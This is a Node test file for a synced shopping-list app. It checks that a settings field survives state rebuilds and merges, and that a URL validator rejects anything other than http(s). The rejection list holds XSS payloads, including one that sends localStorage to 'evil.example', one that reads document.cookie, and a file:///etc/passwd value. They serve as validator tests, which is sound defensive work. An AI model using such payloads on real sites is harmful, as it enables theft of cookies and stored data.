/*
 * The synced-settings map and the external-URL validator.
 *
 * Two things are checked here. First, that a setting survives every function
 * that rebuilds list state: those functions name their fields explicitly
 * (`{ v: 1, items, history, settings }`), so a new field is dropped by any
 * site that forgets it — and a dropped setting looks like a value that
 * silently reverts, which is painful to track down. Every state-producing
 * function gets a round-trip test.
 *
 * Second, that safeExternalUrl rejects anything that isn't http(s). The
 * recipes address arrives from an event any device holding the key can write,
 * so a javascript: or data: URL there would be a stored injection.
 *
 * Run: node tests/state.test.mjs
 */
import { readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import { dirname, join } from 'node:path';
import assert from 'node:assert/strict';

const root = join(dirname(fileURLToPath(import.meta.url)), '..');
const src = readFileSync(join(root, 'index.html'), 'utf8');

/* ---- load the app's pure logic ------------------------------------------
 * Everything from the config block down to the controller is free of DOM and
 * network use, so it can be evaluated directly. Taking it from index.html
 * rather than copying it means these tests exercise the shipped code.
 */
const start = src.indexOf('/* --- config');
const end = src.indexOf('/* --- controller');
assert.ok(start > 0 && end > start, 'could not locate the pure-logic section');
const logic = src.slice(start, end);

const EXPORTS = [
  'EMPTY_STATE', 'HISTORY_CAP', 'MAX_PLAINTEXT_BYTES', 'DEFAULT_RECIPES_URL',
  'RECIPES_URL_KEY', 'TOMBSTONE_TTL_MS', 'safeExternalUrl', 'stateBytes',
  'addItem', 'setFields', 'setChecked', 'setQty', 'setName', 'setPrio',
  'removeItem', 'restoreItem', 'mergeList', 'mergeSettings', 'mergeHistory',
  'pruneTombstones', 'forgetName', 'rememberName', 'setSetting', 'readSetting',
  'statesEqual', 'visibleItems', 'recentNames',
];
// The logic section calls nothing from these modules at load time; the stubs
// only need to exist so the declarations evaluate.
const stub = 'const getPublicKey=()=>new Uint8Array(32), nip44v2={utils:{}}, '
  + 'sha256=()=>new Uint8Array(32), nip19={}, bytesToHex=()=>"", '
  + 'hexToBytes=()=>new Uint8Array(), utf8ToBytes=()=>new Uint8Array(), '
  + 'generateSecretKey=()=>new Uint8Array(32), finalizeEvent=()=>({});\n';
const app = new Function(`${stub}${logic}\nreturn { ${EXPORTS.join(', ')} };`)();

const { EMPTY_STATE, HISTORY_CAP, DEFAULT_RECIPES_URL, RECIPES_URL_KEY,
  safeExternalUrl, addItem, setFields, setChecked, removeItem, mergeList,
  mergeSettings, pruneTombstones, forgetName, rememberName, setSetting,
  readSetting, stateBytes, visibleItems } = app;

let failures = 0;
const check = (name, fn) => {
  try { fn(); console.log(`  ok   ${name}`); }
  catch (e) { failures++; console.log(`  FAIL ${name}\n       ${e.message}`); }
};
const C = 'ab12';
const withSetting = (url = 'https://example.com/r/') =>
  setSetting(EMPTY_STATE, C, RECIPES_URL_KEY, url);

console.log('\nsettings survive every state rebuild');

// If any of these fail, some function rebuilt state without carrying
// `settings` across — the field list in that function needs the new key.
const roundTrips = {
  addItem:        (s) => addItem(s, C, { name: 'Oat milk' }),
  setFields:      (s) => { const a = addItem(s, C, { name: 'Bread' });
                           return setFields(a, C, Object.keys(a.items)[0], { qty: '2' }); },
  setChecked:     (s) => { const a = addItem(s, C, { name: 'Bread' });
                           return setChecked(a, C, Object.keys(a.items)[0], true); },
  removeItem:     (s) => { const a = addItem(s, C, { name: 'Bread' });
                           return removeItem(a, C, Object.keys(a.items)[0]); },
  rememberName:   (s) => rememberName(s, 'Tofu'),
  forgetName:     (s) => forgetName(s, 'Tofu'),
  pruneTombstones:(s) => pruneTombstones(s),
  setSetting:     (s) => setSetting(s, C, 'somethingElse', 'x'),
};
for (const [name, fn] of Object.entries(roundTrips)) {
  check(`${name} keeps settings`, () => {
    const out = fn(withSetting());
    assert.equal(readSetting(out, RECIPES_URL_KEY), 'https://example.com/r/',
      `${name} dropped the settings map`);
  });
}

check('a chain of every mutation keeps settings', () => {
  let s = withSetting();
  s = addItem(s, C, { name: 'Oat milk' });
  s = addItem(s, C, { name: 'Tofu' });
  const [first] = Object.keys(s.items);
  s = setChecked(s, C, first, true);
  s = removeItem(s, C, first);
  s = rememberName(s, 'Tempeh');
  s = forgetName(s, 'Tofu');
  s = pruneTombstones(s);
  assert.equal(readSetting(s, RECIPES_URL_KEY), 'https://example.com/r/');
});

console.log('\nsettings merge like the rest of the CRDT');

check('merge is last-write-wins by timestamp', () => {
  const older = { [RECIPES_URL_KEY]: { v: 'https://old.example/', t: 1000, c: 'aaaa' } };
  const newer = { [RECIPES_URL_KEY]: { v: 'https://new.example/', t: 2000, c: 'bbbb' } };
  assert.equal(mergeSettings(older, newer)[RECIPES_URL_KEY].v, 'https://new.example/');
  assert.equal(mergeSettings(newer, older)[RECIPES_URL_KEY].v, 'https://new.example/');
});

check('merge is commutative, idempotent and associative', () => {
  const a = { x: { v: '1', t: 10, c: 'a' } };
  const b = { x: { v: '2', t: 20, c: 'b' }, y: { v: '3', t: 15, c: 'b' } };
  const c = { y: { v: '4', t: 30, c: 'c' } };
  const j = JSON.stringify;
  assert.equal(j(mergeSettings(a, b)), j(mergeSettings(b, a)), 'not commutative');
  assert.equal(j(mergeSettings(a, a)), j(a), 'not idempotent');
  assert.equal(j(mergeSettings(mergeSettings(a, b), c)),
               j(mergeSettings(a, mergeSettings(b, c))), 'not associative');
});

check('mergeList carries settings from either side', () => {
  const mine = addItem(EMPTY_STATE, C, { name: 'Bread' });
  const theirs = withSetting();
  assert.equal(readSetting(mergeList(mine, theirs), RECIPES_URL_KEY), 'https://example.com/r/');
  assert.equal(readSetting(mergeList(theirs, mine), RECIPES_URL_KEY), 'https://example.com/r/');
});

check('state from before settings existed still merges', () => {
  const legacy = { v: 1, items: {}, history: {} };   // no settings key at all
  const merged = mergeList(legacy, withSetting());
  assert.equal(readSetting(merged, RECIPES_URL_KEY), 'https://example.com/r/');
  assert.deepEqual(readSetting(mergeList(legacy, legacy), RECIPES_URL_KEY), undefined);
});

console.log('\nsafeExternalUrl rejects anything but http(s)');

for (const bad of [
  'javascript:alert(1)',
  'JaVaScRiPt:alert(1)',
  '  javascript:alert(1)',
  '\tjavascript:alert(document.cookie)',
  'javascript:fetch("https://evil.example/"+localStorage.getItem("x"))',
  'data:text/html,<script>alert(1)</script>',
  'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
  'vbscript:msgbox(1)',
  'file:///etc/passwd',
  'blob:https://pantrylist.net/abc',
  'about:blank',
  'chrome://settings',
  'intent://scan/#Intent;scheme=zxing;end',
  'ws://pantrylist.net',
  '//evil.example/path',          // scheme-relative: no scheme to check
  '/relative/path',
  'recipes.html',
  '',
  '   ',
  null,
  undefined,
  42,
  {},
  [],
]) {
  check(`rejects ${JSON.stringify(bad)}`, () => {
    assert.equal(safeExternalUrl(bad), DEFAULT_RECIPES_URL,
      `${JSON.stringify(bad)} was not replaced by the default`);
  });
}

console.log('\nsafeExternalUrl accepts real addresses');

check('accepts the default', () => {
  assert.equal(safeExternalUrl(DEFAULT_RECIPES_URL), DEFAULT_RECIPES_URL);
});
check('accepts https and http', () => {
  assert.equal(safeExternalUrl('https://example.com/recipes/'), 'https://example.com/recipes/');
  assert.equal(safeExternalUrl('http://example.com/recipes/'), 'http://example.com/recipes/');
});
check('accepts a port, query and fragment', () => {
  assert.equal(safeExternalUrl('https://example.com:8443/r?a=1#x'), 'https://example.com:8443/r?a=1#x');
});
check('trims surrounding whitespace', () => {
  assert.equal(safeExternalUrl('  https://example.com/r  '), 'https://example.com/r');
});

console.log('\nthe rejected value never reaches an href');

check('setSetting stores nothing dangerous even if called directly', () => {
  // The action validates on the way in; this checks the read path is also
  // safe for a value written by some other device or an older build.
  const poisoned = setSetting(EMPTY_STATE, C, RECIPES_URL_KEY, 'javascript:alert(1)');
  assert.equal(safeExternalUrl(readSetting(poisoned, RECIPES_URL_KEY)), DEFAULT_RECIPES_URL);
});

console.log('\nthe setting is cheap enough to be worth syncing');

check('one URL setting costs well under a hundred bytes', () => {
  const cost = stateBytes(withSetting(DEFAULT_RECIPES_URL)) - stateBytes(EMPTY_STATE);
  assert.ok(cost < 120, `settings map cost ${cost} B`);
  console.log(`       (costs ${cost} B of the ${app.MAX_PLAINTEXT_BYTES} B budget)`);
});

console.log('\nexisting behaviour still holds');

check('history stays capped at HISTORY_CAP', () => {
  let s = EMPTY_STATE;
  for (let i = 0; i < HISTORY_CAP + 25; i++) s = rememberName(s, `Item ${i}`);
  assert.equal(Object.keys(pruneTombstones(s).history).length, HISTORY_CAP);
});

check('visibleItems still hides deleted items', () => {
  let s = addItem(EMPTY_STATE, C, { name: 'Bread' });
  const id = Object.keys(s.items)[0];
  assert.equal(visibleItems(s).length, 1);
  assert.equal(visibleItems(removeItem(s, C, id)).length, 0);
});

console.log(failures ? `\n${failures} failing\n` : '\nall passing\n');
process.exit(failures ? 1 : 0);
